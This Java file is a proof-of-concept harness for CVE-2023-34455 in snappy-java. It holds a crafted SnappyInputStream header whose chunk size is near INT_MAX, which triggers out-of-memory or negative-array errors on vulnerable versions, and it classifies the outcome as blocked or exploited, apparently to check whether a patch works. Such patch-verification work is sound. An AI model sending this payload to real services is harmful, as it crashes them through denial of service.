package poc;

import java.io.ByteArrayInputStream;
import java.io.InputStream;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Constructor;

/**
 * CVE-2023-34455 PoC: snappy-java SnappyInputStream chunkSize header DoS.
 *
 * - Vulnerable snappy-java <=1.1.10.0: SnappyInputStream.hasNextChunk() reads
 *   chunkSize from the stream and allocates `new byte[chunkSize]` without sign
 *   or bounds check. A maliciously crafted header with chunkSize = INT_MAX
 *   triggers OutOfMemoryError; negative chunkSize triggers
 *   NegativeArraySizeException.
 *
 * - Patched snappy-java 1.1.10.1+: explicit `chunkSize < 0` check + OOM catch,
 *   both throwing SnappyError(INVALID_CHUNK_SIZE).
 */
public class SnappyHarness {
    static final int EXIT_BLOCKED = 0;
    static final int EXIT_EXPLOIT_REACHED = 1;

    public static void main(String[] args) throws Exception {
        // SnappyInputStream header format:
        //   magic[8]: 0x82 0x53 0x4E 0x41 0x50 0x50 0x59 0x00   ('S','N','A','P','P','Y' + magic byte)
        //   version[4]: 0x00 0x00 0x00 0x01
        //   compatVersion[4]: 0x00 0x00 0x00 0x01
        // First chunk:
        //   chunkSize[4]: 0x7F 0xFF 0xFF 0xFE  (almost INT_MAX, big-endian)
        byte[] payload = new byte[]{
            (byte) 0x82, 'S', 'N', 'A', 'P', 'P', 'Y', 0x00,
            0x00, 0x00, 0x00, 0x01,
            0x00, 0x00, 0x00, 0x01,
            (byte) 0x7F, (byte) 0xFF, (byte) 0xFF, (byte) 0xFE,
        };

        Class<?> sisCls = Class.forName("org.xerial.snappy.SnappyInputStream");
        Constructor<?> ctor = sisCls.getConstructor(InputStream.class);

        InputStream sis = null;
        try {
            sis = (InputStream) ctor.newInstance(new ByteArrayInputStream(payload));
            byte[] buf = new byte[1024];
            sis.read(buf);
            System.out.println("OUTCOME: EXPLOIT_REACHED");
            System.out.println("DETAIL : read() completed without rejection");
            System.exit(EXIT_EXPLOIT_REACHED);
        } catch (InvocationTargetException ite) {
            handle(ite.getCause());
        } catch (Throwable t) {
            handle(t);
        }
    }

    static void handle(Throwable cause) {
        StringBuilder chain = new StringBuilder();
        Throwable t = cause;
        while (t != null) {
            chain.append(t.getClass().getName()).append(": ").append(t.getMessage()).append("\n");
            t = t.getCause();
        }
        String low = chain.toString().toLowerCase();
        String fc = cause == null ? "" : cause.getClass().getName();
        String msg = cause == null ? "" : (cause.getMessage() == null ? "" : cause.getMessage());

        boolean blocked =
                low.contains("invalid_chunk_size")
             || low.contains("invalid chunk size")
             || low.contains("chunksize is too big")
             || low.contains("snappy.invalid")
             || (low.contains("snappyerror") && (low.contains("chunk") || low.contains("invalid")));
        boolean exploitReached =
                low.contains("outofmemoryerror")
             || low.contains("negativearraysizeexception");

        if (blocked) {
            System.out.println("OUTCOME: BLOCKED");
            System.out.println("CAUSE  : " + fc);
            System.out.println("MSG    : " + msg);
            System.exit(EXIT_BLOCKED);
        }
        if (exploitReached) {
            System.out.println("OUTCOME: EXPLOIT_REACHED");
            System.out.println("CAUSE  : " + fc);
            System.out.println("MSG    : " + msg);
            System.exit(EXIT_EXPLOIT_REACHED);
        }
        System.out.println("OUTCOME: EXPLOIT_REACHED (unclassified)");
        System.out.println("CAUSE  : " + fc);
        System.out.println("MSG    : " + msg);
        System.exit(EXIT_EXPLOIT_REACHED);
    }
}
